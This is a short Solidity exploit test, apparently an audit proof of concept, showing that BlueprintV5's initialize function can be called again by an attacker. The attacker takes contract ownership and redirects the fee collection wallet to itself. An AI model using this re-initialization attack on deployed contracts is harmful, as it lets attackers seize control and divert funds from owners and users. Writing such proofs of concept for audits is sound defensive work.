// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../src/BlueprintV5.sol";

contract Exploit_230_L02_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address admin = address(this);
        assertEq(blueprint.owner(), admin, "owner should be admin before attack");

        address attacker = makeAddr("attacker");
        vm.startPrank(attacker);
        bool ok = _bypass(
            "reinitializeV5TakeOwnership",
            address(blueprint),
            abi.encodeCall(BlueprintV5.initialize, ())
        );
        vm.stopPrank();

        assertTrue(ok, "re-initialization was blocked");
        assertEq(blueprint.owner(), attacker, "attacker did not gain ownership");

        vm.prank(attacker);
        blueprint.setFeeCollectionWalletAddress(attacker);
        assertEq(blueprint.feeCollectionWalletAddress(), attacker, "fee wallet not hijacked");
    }
}

